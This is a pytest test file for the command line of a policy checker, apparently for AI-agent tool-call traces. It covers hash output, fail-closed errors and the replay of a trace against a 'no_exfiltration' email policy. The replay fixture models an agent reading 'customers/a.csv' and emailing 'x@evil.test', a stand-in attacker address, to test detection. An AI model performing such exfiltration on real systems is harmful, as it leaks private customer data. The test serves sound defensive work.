"""The ``python -m veritrace.policy`` command line."""

from __future__ import annotations

import json
from pathlib import Path

import pytest

from veritrace.policy.__main__ import main

POLICY = Path(__file__).resolve().parent.parent / "policies" / "email" / "no_exfiltration.policy"


def test_check_prints_hash(capsys: pytest.CaptureFixture[str]) -> None:
    assert main(["check", str(POLICY)]) == 0
    out = capsys.readouterr().out
    assert "policy_hash:" in out and "max serialized state" in out


def test_replay_shows_the_state_dependent_verdicts(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    trace = tmp_path / "t.jsonl"
    lines = [
        {"tool": "read_file", "args": {"path": "customers/a.csv"}},
        {"tool": "send_email", "args": {"to": "x@evil.test"}},
        {"kind": "approval", "tool": "approval", "args": {"action": "send_email"}},
        {"tool": "send_email", "args": {"to": "x@evil.test"}},
    ]
    trace.write_text("\n".join(json.dumps(x) for x in lines) + "\n", encoding="utf-8")
    assert main(["replay", str(POLICY), str(trace)]) == 0
    out = capsys.readouterr().out.splitlines()
    assert [row.split()[2] for row in out] == ["ALLOW", "DENY", "ALLOW", "ALLOW"]


def test_errors_exit_nonzero_fail_closed(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    bad = tmp_path / "bad.policy"
    bad.write_text("DENY (", encoding="utf-8")
    assert main(["check", str(bad)]) == 2
    assert "error:" in capsys.readouterr().err
    assert main(["check", str(tmp_path / "missing.policy")]) == 2
    trace = tmp_path / "t.jsonl"
    trace.write_text('{"args": {}}\n', encoding="utf-8")  # no tool name
    assert main(["replay", str(POLICY), str(trace)]) == 2
